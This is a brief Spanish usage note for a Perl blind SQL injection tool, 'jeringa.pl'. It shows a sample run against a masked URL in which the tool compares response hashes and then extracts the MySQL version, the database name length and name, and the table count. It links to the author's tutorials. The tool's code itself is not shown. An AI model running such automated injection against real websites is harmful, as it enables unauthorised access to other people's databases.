Uso:

Solo agregar entre comillas la URL que queremos verificar su vulnerabilidad, incluyendo las variables en la url, que es donde se hará en si la prueba de inyección.

-----------------------------------------------------------------------

ciskosv@BlackAvenger:~/$ perl jeringa.pl "http://www.###./?art=1234"

Obteniendo hashes...

Hash verdadero: 6f337c327ce461481c36b628613300b2

Hash falso: 3db42bb78dc0eb0c61468d6e20e1b5cd

Hashes son diferentes, posible vulnerabilidad de inyeccion


Obteniendo version de BD...

Version 5 de MySQL, excelente obtengamos mas información!



Obteniendo longitud del nombre de la BD...1,2,3,4,5,6,7,8,9

El nombre de la BD tiene 9 caracteres


Obteniendo el nombre de la BD...

xxxxxxxxx


Obteniendo cantidad de tablas que tiene la BD...1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28

La BD tiene 28 tablas


-----------------------------------------------------------------------


Mayor información sobre SQL Injection:

http://ciskosv.blogspot.com/2009/08/sql-injection-basico-iii.html

http://ciskosv.blogspot.com/2009/08/sql-injection-basico-iiii.html